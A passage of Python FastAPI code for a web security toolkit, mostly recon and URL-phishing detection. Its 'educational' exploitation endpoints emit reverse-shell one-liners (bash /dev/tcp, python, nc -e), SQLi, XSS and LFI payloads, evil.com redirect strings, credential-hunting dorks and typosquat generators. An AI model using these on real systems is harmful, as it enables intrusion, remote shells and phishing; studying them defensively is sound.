    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="metadata-extractor", target=url, status="completed", results=results)

@api_router.post("/tools/ssl-info", response_model=ToolResult)
async def ssl_certificate_info(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("ssl-info", input.target, request, user)
    
    import ssl
    domain = input.target.replace('https://', '').replace('http://', '').split('/')[0]
    try:
        context = ssl.create_default_context()
        with socket.create_connection((domain, 443), timeout=10) as sock:
            with context.wrap_socket(sock, server_hostname=domain) as ssock:
                cert = ssock.getpeercert()
                results = {
                    "domain": domain,
                    "issuer": dict(x[0] for x in cert.get('issuer', [])),
                    "subject": dict(x[0] for x in cert.get('subject', [])),
                    "valid_from": cert.get('notBefore'),
                    "valid_until": cert.get('notAfter'),
                    "serial_number": cert.get('serialNumber'),
                    "san": [x[1] for x in cert.get('subjectAltName', [])]
                }
    except Exception as e:
        results = {"domain": domain, "error": str(e)}
    
    return ToolResult(tool_name="ssl-info", target=domain, status="completed", results=results)

@api_router.post("/tools/wayback", response_model=ToolResult)
async def wayback_machine_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("wayback", input.target, request, user)
    
    url = input.target
    try:
        response = requests.get(f"https://archive.org/wayback/available?url={url}", timeout=10)
        data = response.json()
        snapshots = data.get("archived_snapshots", {})
        results = {
            "url": url,
            "available": bool(snapshots),
            "closest_snapshot": snapshots.get("closest", {}),
            "archive_url": snapshots.get("closest", {}).get("url")
        }
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="wayback", target=url, status="completed", results=results)

@api_router.post("/tools/robots-sitemap", response_model=ToolResult)
async def robots_sitemap_analyzer(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("robots-sitemap", input.target, request, user)
    
    domain = input.target if input.target.startswith('http') else f"https://{input.target}"
    results = {"domain": domain, "robots": None, "sitemap": None}
    
    try:
        robots = requests.get(f"{domain}/robots.txt", timeout=10)
        if robots.status_code == 200:
            results["robots"] = {"exists": True, "content": robots.text[:3000], "disallowed": [l for l in robots.text.split('\n') if l.lower().startswith('disallow')]}
    except:
        results["robots"] = {"exists": False}
    
    try:
        sitemap = requests.get(f"{domain}/sitemap.xml", timeout=10)
        if sitemap.status_code == 200:
            results["sitemap"] = {"exists": True, "size": len(sitemap.text)}
    except:
        results["sitemap"] = {"exists": False}
    
    return ToolResult(tool_name="robots-sitemap", target=domain, status="completed", results=results)

@api_router.post("/tools/google-dorks", response_model=ToolResult)
async def google_dorks_generator(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("google-dorks", input.target, request, user)
    
    target = input.target
    dorks = [
        f'site:{target}', f'site:{target} filetype:pdf', f'site:{target} filetype:doc',
        f'site:{target} inurl:admin', f'site:{target} inurl:login', f'site:{target} inurl:backup',
        f'site:{target} intitle:"index of"', f'site:{target} ext:sql', f'site:{target} ext:env',
        f'"{target}" password', f'"{target}" credentials', f'site:{target} inurl:api'
    ]
    results = {"target": target, "dorks": dorks}
    return ToolResult(tool_name="google-dorks", target=target, status="completed", results=results)

@api_router.post("/tools/link-extractor", response_model=ToolResult)
async def link_extractor(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("link-extractor", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        response = requests.get(url, timeout=10)
        links = re.findall(r'href=["\']([^"\']+)["\']', response.text)
        internal = [l for l in links if input.target in l or l.startswith('/')]
        external = [l for l in links if l.startswith('http') and input.target not in l]
        results = {"url": url, "total_links": len(links), "internal_links": internal[:50], "external_links": external[:50]}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="link-extractor", target=url, status="completed", results=results)

@api_router.post("/tools/traceroute", response_model=ToolResult)
async def traceroute(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("traceroute", input.target, request, user)
    
    host = input.target
    try:
        result = subprocess.run(['traceroute', '-m', '15', host], capture_output=True, text=True, timeout=60)
        hops = [line.strip() for line in result.stdout.split('\n')[1:] if line.strip()]
        results = {"host": host, "hops": hops[:15]}
    except Exception as e:
        results = {"host": host, "error": str(e), "note": "Traceroute may require elevated privileges"}
    
    return ToolResult(tool_name="traceroute", target=host, status="completed", results=results)

@api_router.post("/tools/asn-lookup", response_model=ToolResult)
async def asn_lookup(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("asn-lookup", input.target, request, user)
    
    ip = input.target
    try:
        response = requests.get(f"https://api.iptoasn.com/v1/as/ip/{ip}", timeout=10)
        data = response.json()
        results = {"ip": ip, "asn": data.get("as_number"), "as_name": data.get("as_description"), "country": data.get("as_country_code")}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="asn-lookup", target=ip, status="completed", results=results)

@api_router.post("/tools/hash-lookup", response_model=ToolResult)
async def hash_identifier(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("hash-lookup", input.target, request, user)
    
    hash_input = input.target
    length = len(hash_input)
    possible_types = []
    
    if length == 32: possible_types = ["MD5", "MD4", "NTLM"]
    elif length == 40: possible_types = ["SHA-1"]
    elif length == 64: possible_types = ["SHA-256", "SHA-3-256"]
    elif length == 128: possible_types = ["SHA-512", "SHA-3-512"]
    
    results = {"hash": hash_input, "length": length, "possible_types": possible_types}
    return ToolResult(tool_name="hash-lookup", target=hash_input, status="completed", results=results)

@api_router.post("/tools/cve-search", response_model=ToolResult)
async def cve_search(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("cve-search", input.target, request, user)
    
    query = input.target
    try:
        response = requests.get(f"https://cve.circl.lu/api/search/{query}", timeout=15)
        data = response.json()
        cves = data[:10] if isinstance(data, list) else []
        results = {"query": query, "cves": cves, "total": len(data) if isinstance(data, list) else 0}
    except Exception as e:
        results = {"query": query, "error": str(e)}
    
    return ToolResult(tool_name="cve-search", target=query, status="completed", results=results)

@api_router.post("/tools/banner-grab", response_model=ToolResult)
async def banner_grabbing(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("banner-grab", input.target, request, user)
    
    parts = input.target.split(':')
    host = parts[0]
    port = int(parts[1]) if len(parts) > 1 else 80
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((host, port))
        sock.send(b'HEAD / HTTP/1.1\r\nHost: ' + host.encode() + b'\r\n\r\n')
        banner = sock.recv(1024).decode('utf-8', errors='ignore')
        sock.close()
        results = {"host": host, "port": port, "banner": banner}
    except Exception as e:
        results = {"host": host, "port": port, "error": str(e)}
    
    return ToolResult(tool_name="banner-grab", target=input.target, status="completed", results=results)

@api_router.post("/tools/ping-sweep", response_model=ToolResult)
async def ping_sweep(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("ping-sweep", input.target, request, user)
    
    base_ip = input.target
    parts = base_ip.split('.')
    if len(parts) != 4:
        return ToolResult(tool_name="ping-sweep", target=base_ip, status="error", results={"error": "Invalid IP format"})
    
    base = '.'.join(parts[:3])
    alive = []
    
    for i in range(1, 11):
        ip = f"{base}.{i}"
        try:
            result = subprocess.run(['ping', '-c', '1', '-W', '1', ip], capture_output=True, timeout=2)
            if result.returncode == 0:
                alive.append(ip)
        except:
            pass
    
    results = {"network": f"{base}.0/24", "alive_hosts": alive, "scanned": 10}
    return ToolResult(tool_name="ping-sweep", target=base_ip, status="completed", results=results)

# ========== EXPLOITATION TOOLS (Educational) ==========

@api_router.post("/tools/sqli-test", response_model=ToolResult)
async def sql_injection_tester(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("sqli-test", input.target, request, user)
    
    url = input.target
    payloads = ["'", "\"", "' OR '1'='1", "'; DROP TABLE users;--", "1' AND '1'='1"]
    results = {"url": url, "tests": [{"payload": p, "test_url": f"{url}?id={p}"} for p in payloads], "warning": "Educational only. Test on authorized systems."}
    return ToolResult(tool_name="sqli-test", target=url, status="completed", results=results)

@api_router.post("/tools/xss-scan", response_model=ToolResult)
async def xss_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("xss-scan", input.target, request, user)
    
    url = input.target
    payloads = ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '"><script>alert(1)</script>']
    results = {"url": url, "payloads": payloads, "warning": "Educational only."}
    return ToolResult(tool_name="xss-scan", target=url, status="completed", results=results)

@api_router.post("/tools/dir-bruteforce", response_model=ToolResult)
async def directory_bruteforcer(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("dir-bruteforce", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    common_dirs = ['admin', 'login', 'dashboard', 'api', 'backup', 'config', 'uploads']
    found = []
    for d in common_dirs:
        try:
            r = requests.head(f"{url}/{d}", timeout=3)
            if r.status_code < 400:
                found.append({"path": f"/{d}", "status": r.status_code})
        except:
            pass
    
    results = {"url": url, "found_directories": found, "tested": len(common_dirs)}
    return ToolResult(tool_name="dir-bruteforce", target=url, status="completed", results=results)

@api_router.post("/tools/cors-scan", response_model=ToolResult)
async def cors_misconfiguration_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("cors-scan", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        r = requests.get(url, headers={'Origin': 'https://evil.com'}, timeout=10)
        acao = r.headers.get('Access-Control-Allow-Origin', '')
        vulnerable = acao == '*' or acao == 'https://evil.com'
        results = {"url": url, "acao": acao, "vulnerable": vulnerable}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="cors-scan", target=url, status="completed", results=results)

@api_router.post("/tools/open-redirect", response_model=ToolResult)
async def open_redirect_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("open-redirect", input.target, request, user)
    
    url = input.target
    payloads = ['//evil.com', 'https://evil.com', '/\\evil.com']
    results = {"url": url, "test_payloads": [f"{url}?redirect={p}" for p in payloads], "warning": "Educational only"}
    return ToolResult(tool_name="open-redirect", target=url, status="completed", results=results)

@api_router.post("/tools/lfi-test", response_model=ToolResult)
async def lfi_tester(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("lfi-test", input.target, request, user)
    
    url = input.target
    payloads = ['../../../etc/passwd', '....//....//etc/passwd']
    results = {"url": url, "payloads": payloads, "warning": "Educational only"}
    return ToolResult(tool_name="lfi-test", target=url, status="completed", results=results)

@api_router.post("/tools/jwt-analyzer", response_model=ToolResult)
async def jwt_analyzer(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("jwt-analyzer", input.target, request, user)
    
    token = input.target
    parts = token.split('.')
    if len(parts) != 3:
        return ToolResult(tool_name="jwt-analyzer", target=token, status="error", results={"error": "Invalid JWT"})
    
    try:
        header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
        vulnerabilities = []
        if header.get('alg') == 'none':
            vulnerabilities.append("Algorithm 'none' - signature not required!")
        results = {"header": header, "payload": payload, "vulnerabilities": vulnerabilities}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="jwt-analyzer", target=token[:50], status="completed", results=results)

@api_router.post("/tools/payload-encoder", response_model=ToolResult)
async def payload_encoder(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("payload-encoder", input.target, request, user)
    
    payload = input.target
    results = {
        "original": payload,
        "base64": base64.b64encode(payload.encode()).decode(),
        "url_encoded": requests.utils.quote(payload),
        "hex": payload.encode().hex(),
        "unicode": ''.join(f'\\u{ord(c):04x}' for c in payload)
    }
    return ToolResult(tool_name="payload-encoder", target=payload, status="completed", results=results)

@api_router.post("/tools/reverse-shell", response_model=ToolResult)
async def reverse_shell_generator(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("reverse-shell", input.target, request, user)
    
    parts = input.target.split(':')
    ip = parts[0]
    port = parts[1] if len(parts) > 1 else '4444'
    
    shells = {
        "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
        "python": f"python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
        "netcat": f"nc -e /bin/sh {ip} {port}",
    }
    results = {"ip": ip, "port": port, "shells": shells, "warning": "For authorized testing only!"}
    return ToolResult(tool_name="reverse-shell", target=input.target, status="completed", results=results)

@api_router.post("/tools/clickjacking", response_model=ToolResult)
async def clickjacking_tester(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("clickjacking", input.target, request, user)
    
    url = input.target if input.target.startswith('http') else f"https://{input.target}"
    try:
        r = requests.head(url, timeout=10)
        xfo = r.headers.get('X-Frame-Options', '')
        csp = r.headers.get('Content-Security-Policy', '')
        vulnerable = not xfo and 'frame-ancestors' not in csp
        results = {"url": url, "x_frame_options": xfo or "NOT SET", "vulnerable": vulnerable, "poc_iframe": f'<iframe src="{url}"></iframe>'}
    except Exception as e:
        results = {"error": str(e)}
    
    return ToolResult(tool_name="clickjacking", target=url, status="completed", results=results)

# ========== STRESS TESTING (Simulated) ==========

@api_router.post("/tools/stress-simulate", response_model=ToolResult)
async def stress_test_simulate(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("stress-simulate", input.target, request, user)
    
    target = input.target
    results = {
        "target": target,
        "status": "SIMULATED",
        "warning": "STRESS TESTING IS EDUCATIONAL ONLY. Never attack systems without authorization.",
        "simulated_requests": 100,
        "simulated_duration": "5s"
    }
    return ToolResult(tool_name="stress-simulate", target=target, status="completed", results=results)

# ========== PHISHING SIMULATION ==========

@api_router.post("/tools/homoglyph", response_model=ToolResult)
async def homoglyph_generator(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("homoglyph", input.target, request, user)
    
    domain = input.target
    homoglyphs = {'a': 'а', 'e': 'е', 'o': 'о', 'c': 'с', 'p': 'р'}
    variants = [domain]
    for orig, fake in homoglyphs.items():
        if orig in domain:
            variants.append(domain.replace(orig, fake))
    
    results = {"original": domain, "homoglyph_variants": variants[:10], "warning": "For security awareness only"}
    return ToolResult(tool_name="homoglyph", target=domain, status="completed", results=results)

@api_router.post("/tools/typosquat", response_model=ToolResult)
async def typosquatting_generator(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("typosquat", input.target, request, user)
    
    domain = input.target.split('.')[0]
    tld = '.'.join(input.target.split('.')[1:]) or 'com'
    variants = [f"{domain[1:]}.{tld}", f"{domain[:-1]}.{tld}", f"{domain}s.{tld}", f"{domain.replace('o', '0')}.{tld}"]
    
    results = {"original": input.target, "typosquat_variants": variants}
    return ToolResult(tool_name="typosquat", target=input.target, status="completed", results=results)

@api_router.post("/tools/email-header", response_model=ToolResult)
async def email_header_analyzer(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    await execute_tool("email-header", input.target, request, user)
    
    headers = input.target
    results = {
        "analysis": {
            "received": [l for l in headers.split('\n') if l.lower().startswith('received')],
            "spf": 'SPF' in headers.upper(),
            "dkim": 'DKIM' in headers.upper(),
            "dmarc": 'DMARC' in headers.upper()
        }
    }
    return ToolResult(tool_name="email-header", target="email_headers", status="completed", results=results)

# ========== DEEP LINK FORENSIC SCANNER ==========

@api_router.post("/tools/deep-link-scanner")
async def deep_link_forensic_scanner(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    """Deep Link Forensic Scanner - Comprehensive URL analysis"""
    await execute_tool("deep-link-scanner", input.target, request, user)
    
    url = input.target
    if not url.startswith('http'):
        url = f"https://{url}"
    
    from urllib.parse import urlparse, parse_qs
    import tldextract
    
    parsed = urlparse(url)
    extracted = tldextract.extract(url)
    
    # Initialize results
    trust_score = 100
    risk_level = "LOW"
    indicators = []
    scan_steps = []
    
    # Step 1: Domain Structure Analysis
    scan_steps.append({"step": "Domain Structure Analysis", "status": "scanning"})
    domain_analysis = {
        "full_domain": parsed.netloc,
        "subdomain": extracted.subdomain,
        "domain": extracted.domain,
        "suffix": extracted.suffix,
        "tld": extracted.suffix,
        "path": parsed.path,
        "query": parsed.query,
        "fragment": parsed.fragment
    }
    
    # Check for suspicious subdomains
    subdomain_parts = extracted.subdomain.split('.') if extracted.subdomain else []
    suspicious_subdomain_keywords = ['login', 'secure', 'account', 'verify', 'update', 'confirm', 'signin', 'auth', 'bank', 'paypal', 'amazon', 'microsoft', 'google', 'apple', 'facebook']
    
    if len(subdomain_parts) > 3:
        trust_score -= 15
        indicators.append({"type": "warning", "message": f"Excessive subdomain depth ({len(subdomain_parts)} levels)", "severity": "medium"})
    
    for keyword in suspicious_subdomain_keywords:
        if keyword in extracted.subdomain.lower():
            trust_score -= 10
            indicators.append({"type": "danger", "message": f"Suspicious keyword '{keyword}' in subdomain", "severity": "high"})
    
    scan_steps[0]["status"] = "complete"
    scan_steps[0]["findings"] = len([i for i in indicators])
    
    # Step 2: Protocol Security Check
    scan_steps.append({"step": "Protocol Security Check", "status": "scanning"})
    protocol_analysis = {
        "scheme": parsed.scheme,
        "is_https": parsed.scheme == "https",
        "port": parsed.port
    }
    
    if parsed.scheme != "https":
        trust_score -= 20
        indicators.append({"type": "danger", "message": "Not using HTTPS - connection not encrypted", "severity": "high"})
    
    # Check for HTTPS spoofing (HTTP with HTTPS in URL text)
    if "https" in url.lower() and parsed.scheme == "http":
        trust_score -= 25
        indicators.append({"type": "danger", "message": "HTTPS spoofing detected - URL mentions HTTPS but uses HTTP", "severity": "critical"})
    
    scan_steps[1]["status"] = "complete"
    scan_steps[1]["findings"] = 1 if parsed.scheme != "https" else 0
    
    # Step 3: Suspicious Pattern Detection
    scan_steps.append({"step": "Suspicious Pattern Detection", "status": "scanning"})
    suspicious_patterns = {
        "ip_address": bool(re.match(r'\d+\.\d+\.\d+\.\d+', parsed.netloc)),
        "encoded_chars": '%' in url,
        "double_slashes": '//' in parsed.path,
        "at_symbol": '@' in parsed.netloc,
        "excessive_dots": parsed.netloc.count('.') > 4,
        "unicode_chars": any(ord(c) > 127 for c in url),
        "homoglyph_chars": any(c in url for c in ['а', 'е', 'о', 'с', 'р', 'і']),
    }
    
    suspicious_keywords_in_url = ['password', 'passwd', 'login', 'signin', 'verify', 'update', 'secure', 'account', 'confirm', 'suspend', 'locked', 'unusual', 'activity']
    for keyword in suspicious_keywords_in_url:
        if keyword in url.lower():
            suspicious_patterns[f"keyword_{keyword}"] = True
            trust_score -= 5
            indicators.append({"type": "warning", "message": f"Suspicious keyword '{keyword}' in URL", "severity": "medium"})
    
    if suspicious_patterns["ip_address"]:
        trust_score -= 20
        indicators.append({"type": "danger", "message": "URL uses IP address instead of domain name", "severity": "high"})
    
    if suspicious_patterns["at_symbol"]:
        trust_score -= 25
        indicators.append({"type": "danger", "message": "@ symbol in URL - possible credential phishing attempt", "severity": "critical"})
    
    if suspicious_patterns["homoglyph_chars"]:
        trust_score -= 30
        indicators.append({"type": "danger", "message": "Homoglyph (lookalike) characters detected - possible spoofing", "severity": "critical"})
    
    if suspicious_patterns["unicode_chars"]:
        trust_score -= 15
        indicators.append({"type": "warning", "message": "Unicode characters in URL - possible IDN homograph attack", "severity": "medium"})
    
    if suspicious_patterns["encoded_chars"]:
        trust_score -= 5
        indicators.append({"type": "info", "message": "URL contains encoded characters", "severity": "low"})
    
    scan_steps[2]["status"] = "complete"
    scan_steps[2]["findings"] = sum(1 for v in suspicious_patterns.values() if v)
    
    # Step 4: Shortened URL Detection
    scan_steps.append({"step": "URL Shortener Detection", "status": "scanning"})
    shortener_domains = ['bit.ly', 'tinyurl.com', 't.co', 'goo.gl', 'ow.ly', 'is.gd', 'buff.ly', 'adf.ly', 'j.mp', 'tr.im', 'tiny.cc', 'shorturl.at', 'rb.gy', 'cutt.ly']
    is_shortened = any(s in parsed.netloc.lower() for s in shortener_domains)
    
    shortener_analysis = {
        "is_shortened": is_shortened,
        "shortener_service": next((s for s in shortener_domains if s in parsed.netloc.lower()), None),
        "expanded_url": None
    }
    
    if is_shortened:
        trust_score -= 10
        indicators.append({"type": "warning", "message": f"Shortened URL detected ({shortener_analysis['shortener_service']})", "severity": "medium"})
        
        # Try to expand the URL
        try:
            response = requests.head(url, allow_redirects=True, timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
            if response.url != url:
                shortener_analysis["expanded_url"] = response.url
        except:
            shortener_analysis["expanded_url"] = "Could not expand URL"
    
    scan_steps[3]["status"] = "complete"
    scan_steps[3]["findings"] = 1 if is_shortened else 0
    
    # Step 5: Redirect Chain Analysis
    scan_steps.append({"step": "Redirect Chain Analysis", "status": "scanning"})
    redirect_chain = []
    try:
        session = requests.Session()
        response = session.head(url, allow_redirects=False, timeout=5, headers={'User-Agent': 'Mozilla/5.0'})
        redirect_chain.append({"url": url, "status": response.status_code, "type": "initial"})
        
        redirect_count = 0
        current_url = url
        while response.is_redirect and redirect_count < 10:
            redirect_url = response.headers.get('Location', '')
            if not redirect_url:
                break
            if not redirect_url.startswith('http'):
                redirect_url = f"{parsed.scheme}://{parsed.netloc}{redirect_url}"
            
            redirect_chain.append({"url": redirect_url, "status": response.status_code, "type": "redirect"})
            try:
                response = session.head(redirect_url, allow_redirects=False, timeout=5, headers={'User-Agent': 'Mozilla/5.0'})
                current_url = redirect_url
                redirect_count += 1
            except:
                break
        
        if redirect_count > 0:
            redirect_chain.append({"url": current_url, "status": response.status_code, "type": "final"})
    except Exception as e:
        redirect_chain.append({"url": url, "status": "error", "type": "initial", "error": str(e)})
    
    redirect_analysis = {
        "chain": redirect_chain,
        "total_redirects": len(redirect_chain) - 1,
        "crosses_domains": len(set(urlparse(r["url"]).netloc for r in redirect_chain if r.get("url"))) > 1
    }
    
    if redirect_analysis["total_redirects"] > 3:
        trust_score -= 15
        indicators.append({"type": "warning", "message": f"Multiple redirects detected ({redirect_analysis['total_redirects']})", "severity": "medium"})
    
    if redirect_analysis["crosses_domains"]:
        trust_score -= 10
        indicators.append({"type": "warning", "message": "Redirect chain crosses multiple domains", "severity": "medium"})
    
    scan_steps[4]["status"] = "complete"
    scan_steps[4]["findings"] = redirect_analysis["total_redirects"]
    
    # Step 6: Domain Reputation Check
    scan_steps.append({"step": "Domain Reputation Check", "status": "scanning"})
    
    # Check domain age/registration (simulated)
    domain_reputation = {
        "domain": extracted.registered_domain,
        "tld_trust": "high" if extracted.suffix in ['com', 'org', 'net', 'edu', 'gov'] else "medium" if extracted.suffix in ['co', 'io', 'me', 'info'] else "low"
    }
    
    if domain_reputation["tld_trust"] == "low":
        trust_score -= 10
        indicators.append({"type": "info", "message": f"Less common TLD: .{extracted.suffix}", "severity": "low"})
    
    # Check for brand impersonation
    brand_names = ['paypal', 'amazon', 'google', 'microsoft', 'apple', 'facebook', 'instagram', 'netflix', 'bank', 'wells', 'chase', 'citi']
    for brand in brand_names:
        if brand in extracted.domain.lower() and brand not in extracted.registered_domain.lower().split('.')[0]:
            trust_score -= 20
            indicators.append({"type": "danger", "message": f"Possible {brand.title()} brand impersonation", "severity": "high"})
    
    scan_steps[5]["status"] = "complete"
    scan_steps[5]["findings"] = 1 if domain_reputation["tld_trust"] == "low" else 0
    
    # Step 7: Query Parameter Analysis
    scan_steps.append({"step": "Query Parameter Analysis", "status": "scanning"})
    query_params = parse_qs(parsed.query)
    
    sensitive_params = ['password', 'passwd', 'pwd', 'token', 'key', 'secret', 'auth', 'session', 'email', 'user', 'username', 'login', 'credential']
    found_sensitive = []
    for param in query_params.keys():
        if any(s in param.lower() for s in sensitive_params):
            found_sensitive.append(param)
            trust_score -= 10
    
    if found_sensitive:
        indicators.append({"type": "danger", "message": f"Sensitive parameters in URL: {', '.join(found_sensitive)}", "severity": "high"})
    
    query_analysis = {
        "total_params": len(query_params),
        "sensitive_params": found_sensitive,
        "params": {k: v[0] if len(v) == 1 else v for k, v in query_params.items()} if len(query_params) < 10 else "Too many parameters"
    }
    
    scan_steps[6]["status"] = "complete"
    scan_steps[6]["findings"] = len(found_sensitive)
    
    # Calculate final trust score and risk level
    trust_score = max(0, min(100, trust_score))
    
    if trust_score >= 80:
        risk_level = "LOW"
    elif trust_score >= 60:
        risk_level = "MEDIUM"
    elif trust_score >= 40:
        risk_level = "HIGH"
    else:
        risk_level = "CRITICAL"
    
    # Build URL breakdown tree
    url_tree = {
        "protocol": parsed.scheme,
        "subdomain": extracted.subdomain or "(none)",
        "domain": extracted.domain,
        "tld": f".{extracted.suffix}",
        "path": parsed.path or "/",
        "query": parsed.query or "(none)",
        "fragment": parsed.fragment or "(none)"
    }
    
    results = {
        "url": input.target,
        "parsed_url": url,
        "trust_score": trust_score,
        "risk_level": risk_level,
        "scan_steps": scan_steps,
        "url_tree": url_tree,
        "domain_analysis": domain_analysis,
        "protocol_analysis": protocol_analysis,
        "suspicious_patterns": suspicious_patterns,
        "shortener_analysis": shortener_analysis,
        "redirect_analysis": redirect_analysis,
        "domain_reputation": domain_reputation,
        "query_analysis": query_analysis,
        "indicators": sorted(indicators, key=lambda x: {"critical": 0, "high": 1, "medium": 2, "low": 3}.get(x["severity"], 4)),
        "recommendation": "SAFE" if trust_score >= 70 else "CAUTION" if trust_score >= 40 else "AVOID"
    }
    
    return ToolResult(tool_name="deep-link-scanner", target=input.target, status="completed", results=results)

# ========== VULNERABILITY SIMULATOR ==========

@api_router.post("/tools/vuln-simulator")
async def vulnerability_simulator(input: ToolInput, request: Request, user: dict = Depends(get_optional_user)):
    """Simulate safe vulnerability testing scenarios"""
    await execute_tool("vuln-simulator", input.target, request, user)
    
    test_input = input.target
    vuln_type = input.options.get('type', 'all')
    
    vulnerabilities = []
    scan_steps = []
    
    # Step 1: Weak Password Analysis
    scan_steps.append({"step": "Weak Password Analysis", "status": "complete"})
    password_vulns = analyze_password_strength(test_input)
    if password_vulns["is_weak"]:
        vulnerabilities.append({
            "type": "Weak Password",
            "severity": password_vulns["severity"],
            "found": True,
            "details": password_vulns["issues"],
            "fix": "Use a password with at least 12 characters, including uppercase, lowercase, numbers, and symbols"
        })
    
    # Step 2: SQL Injection Pattern Detection
    scan_steps.append({"step": "SQL Injection Detection", "status": "complete"})
    sqli_patterns = ["'", '"', "--", ";", "OR 1=1", "DROP", "SELECT", "UNION", "INSERT", "DELETE", "UPDATE"]
    sqli_found = [p for p in sqli_patterns if p.lower() in test_input.lower()]
    if sqli_found:
        vulnerabilities.append({
            "type": "SQL Injection",
            "severity": "HIGH",
            "found": True,
            "details": f"Detected SQL patterns: {', '.join(sqli_found)}",
            "fix": "Use parameterized queries and input sanitization"
        })
    
    # Step 3: XSS Pattern Detection
    scan_steps.append({"step": "XSS Pattern Detection", "status": "complete"})
    xss_patterns = ["<script", "javascript:", "onerror=", "onload=", "<img", "<svg", "onclick=", "alert("]
    xss_found = [p for p in xss_patterns if p.lower() in test_input.lower()]
    if xss_found:
        vulnerabilities.append({
            "type": "Cross-Site Scripting (XSS)",
            "severity": "HIGH",
            "found": True,
            "details": f"Detected XSS patterns: {', '.join(xss_found)}",
            "fix": "Encode output and use Content Security Policy headers"
        })
    
    # Step 4: Command Injection Detection
    scan_steps.append({"step": "Command Injection Detection", "status": "complete"})
    cmd_patterns = ["|", "&", ";", "`", "$(", "${", ">>", "<<", ">", "<"]
    cmd_found = [p for p in cmd_patterns if p in test_input]
    if cmd_found:
        vulnerabilities.append({
            "type": "Command Injection",
            "severity": "CRITICAL",
            "found": True,
            "details": f"Detected shell metacharacters: {', '.join(cmd_found)}",
            "fix": "Never pass user input directly to shell commands"
        })
    
    # Step 5: Path Traversal Detection
    scan_steps.append({"step": "Path Traversal Detection", "status": "complete"})
    path_patterns = ["../", "..\\", "%2e%2e", "%252e"]
    path_found = [p for p in path_patterns if p.lower() in test_input.lower()]
    if path_found:
        vulnerabilities.append({
            "type": "Path Traversal",
            "severity": "HIGH",
            "found": True,
            "details": f"Detected path traversal patterns: {', '.join(path_found)}",
            "fix": "Validate and sanitize file paths, use allowlists"
        })
    
    # Step 6: LDAP Injection Detection
    scan_steps.append({"step": "LDAP Injection Detection", "status": "complete"})
    ldap_patterns = [")(", "*)(", "\\00", "\\29", "\\28"]
    ldap_found = [p for p in ldap_patterns if p in test_input]
    if ldap_found:
        vulnerabilities.append({
            "type": "LDAP Injection",
            "severity": "MEDIUM",
            "found": True,
            "details": f"Detected LDAP special characters: {', '.join(ldap_found)}",
            "fix": "Escape LDAP special characters in user input"
        })
    
    # Calculate overall risk
    severity_scores = {"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1}
    total_score = sum(severity_scores.get(v["severity"], 0) for v in vulnerabilities)
    
    if total_score >= 8:
        overall_risk = "CRITICAL"
    elif total_score >= 5:
        overall_risk = "HIGH"
    elif total_score >= 2:
        overall_risk = "MEDIUM"
    elif total_score >= 1:
        overall_risk = "LOW"
    else:
        overall_risk = "SAFE"
    
    results = {
        "input_tested": test_input[:100],
        "scan_steps": scan_steps,
        "vulnerabilities": vulnerabilities,
        "vulnerability_count": len(vulnerabilities),
        "overall_risk": overall_risk,
        "risk_score": total_score,
        "is_safe": len(vulnerabilities) == 0,
        "recommendations": [v["fix"] for v in vulnerabilities] if vulnerabilities else ["Input appears safe - no obvious vulnerabilities detected"]
    }
    
    return ToolResult(tool_name="vuln-simulator", target=test_input[:50], status="completed", results=results)

def analyze_password_strength(password: str) -> dict:
    issues = []
    
    if len(password) < 8:
        issues.append("Too short (minimum 8 characters)")
    if len(password) < 12:
